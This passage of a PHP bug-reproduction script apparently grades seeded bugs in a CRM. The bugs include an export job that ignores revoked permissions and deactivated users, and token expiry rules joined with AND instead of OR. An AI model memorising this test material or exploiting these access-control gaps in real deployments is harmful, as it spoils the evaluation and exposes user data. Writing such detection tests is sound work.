                    'removeDupException' => $ctrlRemoveDupException,
                    'duplicateRemainingActiveRows' => $ctrlDupRemainingActiveRows,
                    'existingRemainingActiveRows' => $ctrlExistingRemainingActiveRows,
                ],
            ],
            'userA_scopeNoDelete' => [
                'userId' => $userA->getId(),
                'revert' => [
                    'importId' => $userARevertImportId,
                    'contactId' => $userARevertContactId,
                    'assignedOwnerId' => $userA->getId(),
                    'threwForbidden' => $userARevertThrewForbidden,
                    'exception' => $userARevertException,
                    'remainingActiveRows' => $userARevertRemainingActive,
                    'remainingAnyRows' => $userARevertRemainingAny,
                ],
                'removeDuplicates' => [
                    'importId' => $userADupImportId,
                    'existingContactId' => $userAExistingContactId,
                    'importedDuplicateContactId' => $userADupContactId,
                    'assignedOwnerId' => $userA->getId(),
                    'threwForbidden' => $userADupThrewForbidden,
                    'exception' => $userADupException,
                    'remainingActiveRows' => $userADupRemainingActive,
                    'remainingAnyRows' => $userADupRemainingAny,
                ],
            ],
            'userB_recordOwnDeleteAdminReassigned' => [
                'userId' => $userB->getId(),
                'revert' => [
                    'importId' => $userBRevertImportId,
                    'contactId' => $userBRevertContactId,
                    'reassignedOwnerId' => $admin->getId(),
                    'threwForbidden' => $userBRevertThrewForbidden,
                    'exception' => $userBRevertException,
                    'remainingActiveRows' => $userBRevertRemainingActive,
                    'remainingAnyRows' => $userBRevertRemainingAny,
                ],
                'removeDuplicates' => [
                    'importId' => $userBDupImportId,
                    'existingAdminContactId' => $userBExistingContactId,
                    'importedDuplicateContactId' => $userBDupContactId,
                    'reassignedOwnerId' => $admin->getId(),
                    'threwForbidden' => $userBDupThrewForbidden,
                    'exception' => $userBDupException,
                    'remainingActiveRows' => $userBDupRemainingActive,
                    'remainingAnyRows' => $userBDupRemainingAny,
                ],
            ],
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-08: Export\Jobs\Process::run() executes an idle export job without re-checking
 * $user->isActive() or exportPermission — tested across 3 independent checks:
 *   (a) Positive control: active user with exportPermission='yes' MUST succeed with secret CSV.
 *   (b) Revoked permission check: active user with exportPermission revoked to 'no' MUST fail
 *       with Export status='Failed' and no attachment.
 *   (c) Deactivated user check: inactive user whose exportPermission remains 'yes' MUST fail
 *       with Export status='Failed' and no attachment.
 *
 * (Note: No core scope/entityDefs sets entity-level exportDisabled; the sole core recordDefs
 * exportDisabled=true entity is Notification, which Export\Service::process() already blocks
 * at schedule time before an idle job can be queued.)
 *
 * @return array<string, mixed>
 */
function runBug08ExportJobDeactivatedUserAcl(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_08_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $password = 'QaBug08Pass!123';
    $secretAccountName = 'BUG08 Confidential Export Target Corp';
    $secretAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => $secretAccountName,
    ]);
    $secretAccountId = $secretAccount->getId();

    // Scope export strictly to BUG-08's own created Account ID so Accounts from earlier bugs are never swept in.
    $accountScopeWhere = ItemBuilder::create()
        ->setType(WhereItemType::EQUALS)
        ->setAttribute('id')
        ->setValue($secretAccountId)
        ->build();

    $scopedExportParams = ExportParams::create(Account::ENTITY_TYPE)
        ->withFormat('csv')
        ->withAttributeList(['name'])
        ->withSearchParams(
            SearchParams::create()->withWhere($accountScopeWhere)
        );

    $crashPattern = '/TypeError|ArgumentCountError|PDOException|SQLSTATE|Undefined|Call to|Fatal|ParseError|must be of type|Too few arguments|Cannot access|Cannot instantiate|Class .* not found|Division by zero|Allowed memory size/i';
    $domainRejectionPattern = '/\binactive\b|\bdeactivat|\bnot\s+active\b|\b(?:user|export)\s+is\s+disabled\b|\bdisabled\s+for\b|\bforbidden\b|\bnot\s+allowed\b|\bno\s+access\b|\baccess\s+denied\b|\bpermission\b/i';

    /**
     * Execute Export\Jobs\Process::run() in a fresh system Application container so stale in-memory
     * AclManager state is never reused across checks.
     *
     * @return array{
     *     exportId: string,
     *     finalStatus: string,
     *     attachmentId: ?string,
     *     csvContainsSecret: bool,
     *     threwForbidden: bool,
     *     domainRejection: bool,
     *     unexpectedCrash: bool,
     *     jobException: string,
     * }
     */
    $runExportJob = static function (string $exportId) use (
        $applicationParams,
        $secretAccountName,
        $crashPattern,
        $domainRejectionPattern,
    ): array {
        $cronApp = new Application($applicationParams);
        $cronApp->setupSystemUser();

        /** @var EntityManager $cronEm */
        $cronEm = $cronApp->getContainer()->getByClass(EntityManager::class);
        /** @var ?JobEntity $exportJob */
        $exportJob = $cronEm->getRDBRepositoryByClass(JobEntity::class)
            ->where([
                'className' => ExportProcessJob::class,
                'targetId' => $exportId,
                'targetType' => ExportEntity::ENTITY_TYPE,
                'status' => JobStatus::PENDING,
            ])
            ->order('number', 'DESC')
            ->findOne();
        if ($exportJob === null) {
            throw new RuntimeException(
                "BUG-08 setup failed: Export\\Service did not enqueue a Pending ExportProcessJob for export {$exportId}."
            );
        }

        $jobException = '';
        $threwForbidden = false;
        $domainRejection = false;
        $unexpectedCrash = false;

        $jobRun = reproRunJobCapturingLoggedException($cronApp, $exportJob);
        $e = $jobRun['rethrown'];
        $loggedEx = $jobRun['logged'];
        $innerEx = $jobRun['inner'];
        if ($e instanceof Forbidden) {
            $threwForbidden = true;
            $domainRejection = true;
            $jobException = get_class($e) . ': ' . $e->getMessage();
        } elseif ($e instanceof RuntimeException) {
            $rawMsg = $e->getMessage();
            $jobException = get_class($e) . ': ' . $rawMsg;
            if (preg_match($crashPattern, $rawMsg) === 1) {
                $unexpectedCrash = true;
            } elseif (
                $innerEx !== null
                    ? reproExceptionChainHasForbidden($innerEx)
                    : (reproExceptionChainHasForbidden($loggedEx) || preg_match($domainRejectionPattern, $rawMsg) === 1)
            ) {
                $domainRejection = true;
            } else {
                $unexpectedCrash = true;
            }
        } elseif ($e instanceof Throwable) {
            throw $e;
        }

        $expectedExportJobStatus = $jobException === '' ? JobStatus::SUCCESS : JobStatus::FAILED;
        /** @var ?JobEntity $exportJobAfter */
        $exportJobAfter = $cronEm->getRDBRepositoryByClass(JobEntity::class)->getById($exportJob->getId());
        if ($exportJobAfter === null || $exportJobAfter->getStatus() !== $expectedExportJobStatus) {
            throw new RuntimeException(sprintf(
                'BUG-08 failed: ExportProcessJob %s status=%s (expected %s).',
                $exportJob->getId(),
                $exportJobAfter?->getStatus() ?? 'missing',
                $expectedExportJobStatus,
            ));
        }

        /** @var ?ExportEntity $exportAfter */
        $exportAfter = $cronEm->getRDBRepositoryByClass(ExportEntity::class)->getById($exportId);
        $finalStatus = $exportAfter?->getStatus() ?? 'missing';
        $attachmentId = $exportAfter?->getAttachmentId();

        $csvContainsSecret = false;
        if (is_string($attachmentId) && $attachmentId !== '') {
            /** @var ?Attachment $att */
            $att = $cronEm->getRDBRepositoryByClass(Attachment::class)->getById($attachmentId);
            if ($att !== null) {
                /** @var FileStorageManager $fileStorage */
                $fileStorage = $cronApp->getContainer()->get('fileStorageManager');
                if ($fileStorage->exists($att)) {
                    $csvBody = $fileStorage->getContents($att);
                    $csvContainsSecret = str_contains($csvBody, $secretAccountName);
                }
            }
        }

        return [
            'exportId' => $exportId,
            'finalStatus' => $finalStatus,
            'attachmentId' => $attachmentId,
            'csvContainsSecret' => $csvContainsSecret,
            'threwForbidden' => $threwForbidden,
            'domainRejection' => $domainRejection,
            'unexpectedCrash' => $unexpectedCrash,
            'jobException' => $jobException,
        ];
    };

    /**
     * @param array{
     *     exportId: string,
     *     finalStatus: string,
     *     attachmentId: ?string,
     *     csvContainsSecret: bool,
     *     threwForbidden: bool,
     *     domainRejection: bool,
     *     unexpectedCrash: bool,
     *     jobException: string,
     * } $run
     */
    $classifyNegativeCheck = static function (array $run): string {
        if ($run['unexpectedCrash']) {
            return 'ERROR';
        }
        if (
            $run['finalStatus'] === ExportEntity::STATUS_SUCCESS
            && $run['attachmentId'] !== null
            && $run['csvContainsSecret']
        ) {
            return 'BYPASSED';
        }
        if (
            $run['finalStatus'] === ExportEntity::STATUS_FAILED
            && (
                $run['threwForbidden']
                || $run['domainRejection']
                || $run['jobException'] === ''
            )
            && $run['attachmentId'] === null
            && !$run['csvContainsSecret']
        ) {
            return 'BLOCKED';
        }

        return 'ERROR';
    };

    // Check (a) Positive control: active user with exportPermission='yes' queues idle export and runs Process::run().
    $ctrlUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug08_ctrl',
        $password,
        [
            Account::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
        [
            'exportPermission' => Table::LEVEL_YES,
        ],
    );
    $ctrlApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug08_ctrl', $password);
    $ctrlExportId = $ctrlApp->getInjectableFactory()->create(ExportService::class)->process(
        $scopedExportParams,
        ExportServiceParams::create()->withIsIdle(true),
    )->getId();
    if ($ctrlExportId === null || $ctrlExportId === '') {
        throw new RuntimeException('BUG-08 check (a) setup failed: idle ExportService::process() returned empty exportId.');
    }
    $ctrlRun = $runExportJob($ctrlExportId);
    $positiveControlPassed = !$ctrlRun['unexpectedCrash']
        && !$ctrlRun['threwForbidden']
        && $ctrlRun['jobException'] === ''
        && $ctrlRun['finalStatus'] === ExportEntity::STATUS_SUCCESS
        && $ctrlRun['attachmentId'] !== null
        && $ctrlRun['csvContainsSecret'];

    // Check (b) Revoked permission check (active user): exportPermission revoked 'yes' -> 'no', user remains active.
    $revokedUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug08_revoked',
        $password,
        [
            Account::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
        [
            'exportPermission' => Table::LEVEL_YES,
        ],
    );
    $revokedApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug08_revoked', $password);
    $revokedExportId = $revokedApp->getInjectableFactory()->create(ExportService::class)->process(
        $scopedExportParams,
        ExportServiceParams::create()->withIsIdle(true),
    )->getId();
    if ($revokedExportId === null || $revokedExportId === '') {
        throw new RuntimeException('BUG-08 check (b) setup failed: idle ExportService::process() returned empty exportId.');
    }
    $revokedRole = $em->getRDBRepository(Role::ENTITY_TYPE)
        ->where(['name' => 'repro_bug08_revoked_role'])
        ->findOne();
    if ($revokedRole === null) {
        throw new RuntimeException('BUG-08 check (b) setup failed: repro_bug08_revoked_role not found.');
    }
    $revokedRole->set('exportPermission', Table::LEVEL_NO);
    $em->saveEntity($revokedRole);
    // Clear the user's disk ACL cache (raw ORM saveEntity does not fire RecordHooks\Role\AfterSave).
    $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($revokedUser);

    $revokedRun = $runExportJob($revokedExportId);
    $revokedVerdict = $classifyNegativeCheck($revokedRun);

    // Check (c) Deactivated user check (permission still 'yes'): user deactivated while exportPermission remains 'yes'.
    $inactiveUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug08_inactive',
        $password,
        [
            Account::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
        [
            'exportPermission' => Table::LEVEL_YES,
        ],
    );
    $inactiveApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug08_inactive', $password);
    $inactiveExportId = $inactiveApp->getInjectableFactory()->create(ExportService::class)->process(
        $scopedExportParams,
        ExportServiceParams::create()->withIsIdle(true),
    )->getId();
    if ($inactiveExportId === null || $inactiveExportId === '') {
        throw new RuntimeException('BUG-08 check (c) setup failed: idle ExportService::process() returned empty exportId.');
    }
    $inactiveUser->set(User::FIELD_IS_ACTIVE, false);
    $em->saveEntity($inactiveUser);

    $inactiveRun = $runExportJob($inactiveExportId);
    $inactiveVerdict = $classifyNegativeCheck($inactiveRun);

    if (!$positiveControlPassed || $revokedVerdict === 'ERROR' || $inactiveVerdict === 'ERROR') {
        $status = 'ERROR';
    } elseif ($revokedVerdict === 'BYPASSED' || $inactiveVerdict === 'BYPASSED') {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_08_ID,
        'status' => $status,
        'expected' => 'Scoped idle Export (a) succeeds with secret CSV for active authorized user (positive control), '
            . 'and Export\\Jobs\\Process::run() blocks BOTH (b) active user whose exportPermission was revoked to \'no\' '
            . 'and (c) deactivated user whose exportPermission remains \'yes\', failing without attachment or PHP/SQL crash.',
        'actual' => sprintf(
            '(a) PositiveControl=%s (status=%s, csvSecret=%s); '
            . '(b) RevokedPermActiveUser=%s (status=%s, attachment=%s, csvSecret=%s, err=%s); '
            . '(c) DeactivatedUserPermYes=%s (status=%s, attachment=%s, csvSecret=%s, err=%s).',
            $positiveControlPassed ? 'PASS' : 'FAIL',
            $ctrlRun['finalStatus'],
            $ctrlRun['csvContainsSecret'] ? 'YES' : 'NO',
            $revokedVerdict,
            $revokedRun['finalStatus'],
            $revokedRun['attachmentId'] ?? 'null',
            $revokedRun['csvContainsSecret'] ? 'YES' : 'NO',
            $revokedRun['jobException'] !== '' ? $revokedRun['jobException'] : 'none',
            $inactiveVerdict,
            $inactiveRun['finalStatus'],
            $inactiveRun['attachmentId'] ?? 'null',
            $inactiveRun['csvContainsSecret'] ? 'YES' : 'NO',
            $inactiveRun['jobException'] !== '' ? $inactiveRun['jobException'] : 'none',
        ),
        'evidence' => [
            'secretAccountId' => $secretAccountId,
            'checkA_positiveControl' => array_merge(
                ['userId' => $ctrlUser->getId(), 'passed' => $positiveControlPassed],
                $ctrlRun,
            ),
            'checkB_revokedPermissionActiveUser' => array_merge(
                ['userId' => $revokedUser->getId(), 'verdict' => $revokedVerdict],
                $revokedRun,
            ),
            'checkC_deactivatedUserPermissionStillYes' => array_merge(
                ['userId' => $inactiveUser->getId(), 'verdict' => $inactiveVerdict],
                $inactiveRun,
            ),
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-09 (WF-01): Deleting primary Account A1 leaves Contact.account_id dangling on deleted A1
 * and prevents Hooks\Contact\Accounts::setPrimary() from promoting active Account A2 even after
 * saving Contact with accountsIds=[A2].
 *
 * @return array<string, mixed>
 */
function runBug09AccountDeleteContactDanglingFk(
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_09_ID];

    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var EntityManager $em */
    $em = $adminApp->getContainer()->getByClass(EntityManager::class);
    /** @var ServiceContainer $sc */
    $sc = $adminApp->getContainer()->getByClass(ServiceContainer::class);
    $accountService = $sc->getByClass(Account::class);
    $contactService = $sc->getByClass(Contact::class);

    $a1 = $accountService->create((object) ['name' => 'BUG09 Primary Deleted Corp'], CreateParams::create())->getEntity();
    $a2 = $accountService->create((object) ['name' => 'BUG09 Secondary Surviving Corp'], CreateParams::create())->getEntity();
    $a3 = $accountService->create((object) ['name' => 'BUG09 Tertiary Surviving Corp'], CreateParams::create())->getEntity();
    $a1Id = $a1->getId();
    $a2Id = $a2->getId();
    $a3Id = $a3->getId();

    $c1 = $contactService->create((object) [
        'firstName' => 'BUG09',
        'lastName' => 'DanglingFk',
        Contact::ATTR_ACCOUNT_ID => $a1Id,
        'accountsIds' => [$a1Id, $a2Id],
    ], CreateParams::create())->getEntity();
    $c1Id = $c1->getId();

    // Positive control: verify Contact persisted primary account_id = A1 before deleting A1.
    $rawAccountIdBefore = $em->getSqlExecutor()
        ->execute("SELECT account_id FROM contact WHERE id = '{$c1Id}'")
        ->fetchColumn();
    if ($rawAccountIdBefore !== $a1Id) {
        throw new RuntimeException(sprintf(
            'BUG-09 setup failed: expected contact.account_id=%s before A1 delete, got %s.',
            $a1Id,
            is_string($rawAccountIdBefore) ? $rawAccountIdBefore : var_export($rawAccountIdBefore, true),
        ));
    }

    $accountService->delete($a1Id, DeleteParams::create());

    // Query raw contact.account_id immediately after deleting A1 (before saving Contact).
    // A valid fix must clear or promote contact.account_id during Account::delete() — never leave deleted A1 dangling.
    $rawAccountIdAfterDelete = $em->getSqlExecutor()
        ->execute("SELECT account_id FROM contact WHERE id = '{$c1Id}'")
        ->fetchColumn();
    $rawAccountIdImmediatelyAfterDelete = is_string($rawAccountIdAfterDelete) ? $rawAccountIdAfterDelete : null;

    // User saves Contact with a genuine accountsIds change ([A2, A3]) so even if Account::delete() used
    // ON DELETE SET NULL (clearing account_id=NULL while loadLinkMultipleField already filtered deleted A1),
    // isAttributeChanged('accountsIds') is true and Hooks\Contact\Accounts::setPrimary() promotes surviving A2.
    $contactService->update($c1Id, (object) [
        'accountsIds' => [$a2Id, $a3Id],
    ], UpdateParams::create());

    $c1AfterEdit = $contactService->read($c1Id, ReadParams::create())->getEntity();
    $accountIdAfterEdit = $c1AfterEdit->get(Contact::ATTR_ACCOUNT_ID);
    $accountNameAfterEdit = $c1AfterEdit->get('accountName');
    $rawAccountId = $em->getSqlExecutor()
        ->execute("SELECT account_id FROM contact WHERE id = '{$c1Id}'")
        ->fetchColumn();

    $danglingImmediatelyAfterDelete = $rawAccountIdImmediatelyAfterDelete === $a1Id;
    $danglingAfterEdit = $rawAccountId === $a1Id;
    $immediateStateValid = $rawAccountIdAfterDelete !== false
        && ($rawAccountIdImmediatelyAfterDelete === null || $rawAccountIdImmediatelyAfterDelete === $a2Id);

    if ($danglingImmediatelyAfterDelete || $danglingAfterEdit) {
        $status = 'REPRODUCED';
    } elseif ($immediateStateValid && $rawAccountId === $a2Id && $accountNameAfterEdit === 'BUG09 Secondary Surviving Corp') {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_09_ID,
        'status' => $status,
        'expected' => 'Soft-deleting primary Account A1 must immediately clear or promote contact.account_id '
            . '(never leaving deleted A1 dangling), and subsequently saving Contact with accountsIds=[A2, A3] '
            . 'must keep/promote surviving A2 (accountName=\'BUG09 Secondary Surviving Corp\').',
        'actual' => sprintf(
            'A1=%s (deleted), A2=%s (active), A3=%s (active); immediately after Account::delete(A1) raw contact.account_id=%s; '
            . 'after saving Contact %s with accountsIds=[A2, A3], raw contact.account_id=%s, read accountId=%s, accountName=%s.',
            $a1Id,
            $a2Id,
            $a3Id,
            $rawAccountIdAfterDelete === false
                ? 'MISSING_ROW'
                : (is_string($rawAccountIdAfterDelete) ? $rawAccountIdAfterDelete : 'null'),
            $c1Id,
            $rawAccountId === false ? 'MISSING_ROW' : (is_string($rawAccountId) ? $rawAccountId : 'null'),
            is_string($accountIdAfterEdit) ? $accountIdAfterEdit : 'null',
            is_string($accountNameAfterEdit) ? $accountNameAfterEdit : 'null',
        ),
        'evidence' => [
            'deletedAccountA1Id' => $a1Id,
            'activeAccountA2Id' => $a2Id,
            'activeAccountA3Id' => $a3Id,
            'contactId' => $c1Id,
            'rawAccountIdImmediatelyAfterDelete' => $rawAccountIdImmediatelyAfterDelete,
            'danglingImmediatelyAfterDelete' => $danglingImmediatelyAfterDelete,
            'rawDbAccountIdAfterEdit' => is_string($rawAccountId) ? $rawAccountId : null,
            'danglingAfterEdit' => $danglingAfterEdit,
            'apiAccountIdAfterEdit' => is_string($accountIdAfterEdit) ? $accountIdAfterEdit : null,
            'apiAccountNameAfterEdit' => is_string($accountNameAfterEdit) ? $accountNameAfterEdit : null,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-10 (JOB-01): AuthTokenControl combines authTokenLifetime and authTokenMaxIdleTime
 * with SQL AND instead of OR, defeating both session-expiry policies when both are set.
 *
 * @return array<string, mixed>
 */
function runBug10AuthTokenControlAndVsOr(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_10_ID];

    /** @var Config $origConfig */
    $origConfig = $setupApp->getContainer()->getByClass(Config::class);
    $origLifetime = $origConfig->get('authTokenLifetime');
    $origMaxIdle = $origConfig->get('authTokenMaxIdleTime');

    try {
        $cw = $setupApp->getInjectableFactory()->create(ConfigWriter::class);
        $cw->set('authTokenLifetime', 8);
        $cw->set('authTokenMaxIdleTime', 1);
        $cw->save();

        $jobApp = new Application($applicationParams);
        $jobApp->setupSystemUser();
        /** @var EntityManager $em */
        $em = $jobApp->getContainer()->getByClass(EntityManager::class);
        $admin = $em->getRDBRepositoryByClass(User::class)
            ->where([User::FIELD_USER_NAME => $adminUser])
            ->findOne();
        if ($admin === null) {
            throw new RuntimeException("BUG-10 setup failed: admin user '{$adminUser}' not found.");
        }

        $tokLifetime = $em->createEntity(AuthToken::ENTITY_TYPE, [
            'token' => 'bug10_life_' . uniqid(),
            'hash' => 'bug10_h1',
            'userId' => $admin->getId(),
            'isActive' => true,
        ]);
        $tokIdle = $em->createEntity(AuthToken::ENTITY_TYPE, [
            'token' => 'bug10_idle_' . uniqid(),
            'hash' => 'bug10_h2',
            'userId' => $admin->getId(),
            'isActive' => true,
        ]);
        $tokControl = $em->createEntity(AuthToken::ENTITY_TYPE, [
            'token' => 'bug10_ctrl_' . uniqid(),
            'hash' => 'bug10_h3',
            'userId' => $admin->getId(),
            'isActive' => true,
        ]);
        $tokBothExpired = $em->createEntity(AuthToken::ENTITY_TYPE, [
            'token' => 'bug10_both_' . uniqid(),
            'hash' => 'bug10_h4',
            'userId' => $admin->getId(),
            'isActive' => true,
        ]);

        // Use UTC_TIMESTAMP() so timestamps match EspoCRM's UTC PHP DateTime regardless of DB session TZ.
        // Lifetime-expired active token (10h old, accessed 5m ago)
        $em->getSqlExecutor()->execute(
            "UPDATE auth_token SET created_at = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 10 HOUR), "
            . "last_access = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 5 MINUTE) WHERE id = '{$tokLifetime->getId()}'"
        );
        // Idle-expired young token (2h old, last accessed 90m ago)
        $em->getSqlExecutor()->execute(
            "UPDATE auth_token SET created_at = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 2 HOUR), "
            . "last_access = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 90 MINUTE) WHERE id = '{$tokIdle->getId()}'"
        );
        // Healthy control token (30m old, accessed 5m ago -> MUST stay active)
        $em->getSqlExecutor()->execute(
            "UPDATE auth_token SET created_at = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 30 MINUTE), "
            . "last_access = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 5 MINUTE) WHERE id = '{$tokControl->getId()}'"
        );
        // Both-expired control token (10h old, last accessed 90m ago -> MUST be deactivated even with AND bug,
        // proving AuthTokenControl::run() actually executed with the 8h/1h config).
        $em->getSqlExecutor()->execute(
            "UPDATE auth_token SET created_at = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 10 HOUR), "
            . "last_access = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 90 MINUTE) WHERE id = '{$tokBothExpired->getId()}'"
        );

        $jobApp->getInjectableFactory()->create(AuthTokenControl::class)->run();

        $lifeActive = (int) $em->getSqlExecutor()
            ->execute("SELECT is_active FROM auth_token WHERE id = '{$tokLifetime->getId()}'")
            ->fetchColumn();
        $idleActive = (int) $em->getSqlExecutor()
            ->execute("SELECT is_active FROM auth_token WHERE id = '{$tokIdle->getId()}'")
            ->fetchColumn();
        $ctrlActive = (int) $em->getSqlExecutor()
            ->execute("SELECT is_active FROM auth_token WHERE id = '{$tokControl->getId()}'")
            ->fetchColumn();
        $bothActive = (int) $em->getSqlExecutor()
            ->execute("SELECT is_active FROM auth_token WHERE id = '{$tokBothExpired->getId()}'")
            ->fetchColumn();

        if ($ctrlActive !== 1 || $bothActive !== 0) {
            $status = 'ERROR';
        } elseif ($lifeActive === 1 || $idleActive === 1) {
            $status = 'REPRODUCED';
        } else {
            $status = 'FIXED';
        }

        return [
            'bugId' => BUG_10_ID,
            'status' => $status,
            'expected' => 'With authTokenLifetime=8h and authTokenMaxIdleTime=1h, AuthTokenControl::run() '
                . 'deactivates BOTH lifetime-expired (10h/5m) and idle-expired (2h/90m) tokens while keeping healthy control active (and deactivating both-expired control).',
            'actual' => sprintf(
                'After AuthTokenControl::run(): lifetimeExpiredActive=%d, idleExpiredActive=%d, healthyControlActive=%d, bothExpiredControlActive=%d.',
                $lifeActive,
                $idleActive,
                $ctrlActive,
                $bothActive,
            ),
            'evidence' => [
                'lifetimeTokenId' => $tokLifetime->getId(),
                'idleTokenId' => $tokIdle->getId(),
                'controlTokenId' => $tokControl->getId(),
                'bothExpiredControlTokenId' => $tokBothExpired->getId(),
                'lifetimeExpiredStillActive' => $lifeActive === 1,
                'idleExpiredStillActive' => $idleActive === 1,
                'healthyControlActive' => $ctrlActive === 1,
                'bothExpiredControlDeactivated' => $bothActive === 0,
            ],
            'sourceFile' => $sourceFile,
        ];
    } finally {
        $cwRestore = $setupApp->getInjectableFactory()->create(ConfigWriter::class);
        $cwRestore->set('authTokenLifetime', $origLifetime);
        $cwRestore->set('authTokenMaxIdleTime', $origMaxIdle);
        $cwRestore->save();
    }
}

/**
 * BUG-11 (JOB-02): QueueUtil::removePendingJobDuplicates() uses limit(0, 1000) without keeping
 * one run and without filtering executeTime <= NOW(), wiping ALL overdue and future Pending jobs.
 *
 * @return array<string, mixed>
 */
function runBug11QueueDedupWipesAllPending(Application $setupApp): array
{
    $sourceFile = BUG_SOURCE_FILES[BUG_11_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $cleanupSched = $em->getRDBRepository(ScheduledJob::ENTITY_TYPE)
        ->where(['job' => 'Cleanup'])
        ->findOne();
    if ($cleanupSched === null) {
        throw new RuntimeException('BUG-11 setup failed: Cleanup ScheduledJob not found.');
    }
    $schedId = $cleanupSched->getId();

    // Deterministic non-preparable unrelated ScheduledJob (AuthTokenControl is default & non-preparable).
    $otherSched = $em->getRDBRepository(ScheduledJob::ENTITY_TYPE)
        ->where(['job' => 'AuthTokenControl', 'id!=' => $schedId])
        ->order('id')
        ->findOne();
    if ($otherSched === null) {
        $otherSched = $em->getRDBRepository(ScheduledJob::ENTITY_TYPE)
            ->where(['id!=' => $schedId])
            ->order('id')
            ->findOne();
    }
    if ($otherSched === null) {
        throw new RuntimeException('BUG-11 setup failed: secondary unrelated ScheduledJob not found.');
    }
    $otherSchedId = $otherSched->getId();

    $em->getSqlExecutor()->execute("DELETE FROM job WHERE scheduled_job_id IN ('{$schedId}', '{$otherSchedId}')");

    $jOverdue1 = $em->createEntity(JobEntity::ENTITY_TYPE, [
        'name' => 'BUG11 Cleanup overdue 1',
        'scheduledJobId' => $schedId,
        'status' => JobStatus::PENDING,
    ]);
    $jOverdue2 = $em->createEntity(JobEntity::ENTITY_TYPE, [
        'name' => 'BUG11 Cleanup overdue 2',
        'scheduledJobId' => $schedId,
        'status' => JobStatus::PENDING,
    ]);
    $jFuture = $em->createEntity(JobEntity::ENTITY_TYPE, [
        'name' => 'BUG11 Cleanup future',
        'scheduledJobId' => $schedId,
        'status' => JobStatus::PENDING,
    ]);
    // Targeted overdue Pending job on the SAME scheduledJobId (must NOT be wiped by untargeted dedup!).
    $jTargeted = $em->createEntity(JobEntity::ENTITY_TYPE, [
        'name' => 'BUG11 Cleanup targeted overdue',
        'scheduledJobId' => $schedId,
        'targetId' => 'bug11-target-001',
        'targetType' => Account::ENTITY_TYPE,
        'status' => JobStatus::PENDING,
    ]);
    // Single overdue Pending job for an unrelated ScheduledJob (positive isolation control).
    $jUnrelated = $em->createEntity(JobEntity::ENTITY_TYPE, [
        'name' => 'BUG11 Unrelated single overdue',
        'scheduledJobId' => $otherSchedId,
        'status' => JobStatus::PENDING,
    ]);

    $em->getSqlExecutor()->execute(
        "UPDATE job SET execute_time = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 10 MINUTE) WHERE id = '{$jOverdue1->getId()}'"
    );
    $em->getSqlExecutor()->execute(
        "UPDATE job SET execute_time = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 5 MINUTE) WHERE id = '{$jOverdue2->getId()}'"
    );
    $em->getSqlExecutor()->execute(
        "UPDATE job SET execute_time = DATE_ADD(UTC_TIMESTAMP(), INTERVAL 1 HOUR) WHERE id = '{$jFuture->getId()}'"
    );
    $em->getSqlExecutor()->execute(
        "UPDATE job SET execute_time = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 8 MINUTE) WHERE id = '{$jTargeted->getId()}'"
    );
    $em->getSqlExecutor()->execute(
        "UPDATE job SET execute_time = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 7 MINUTE) WHERE id = '{$jUnrelated->getId()}'"
    );

    $setupApp->getInjectableFactory()->create(QueueUtil::class)->removePendingJobDuplicates();

    $remOverdue = (int) $em->getSqlExecutor()
        ->execute(
            "SELECT COUNT(*) FROM job WHERE id IN ('{$jOverdue1->getId()}', '{$jOverdue2->getId()}') "
            . "AND status = 'Pending' AND deleted = 0"
        )
        ->fetchColumn();
    $remFuture = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM job WHERE id = '{$jFuture->getId()}' AND status = 'Pending' AND deleted = 0")
        ->fetchColumn();
    $remTargeted = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM job WHERE id = '{$jTargeted->getId()}' AND status = 'Pending' AND deleted = 0")
        ->fetchColumn();
    $remUnrelated = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM job WHERE id = '{$jUnrelated->getId()}' AND status = 'Pending' AND deleted = 0")
        ->fetchColumn();

    if ($remOverdue === 0 || $remFuture === 0 || $remTargeted === 0 || $remUnrelated === 0) {
        $status = 'REPRODUCED';
    } elseif ($remOverdue === 1 && $remFuture === 1 && $remTargeted === 1 && $remUnrelated === 1) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_11_ID,
        'status' => $status,
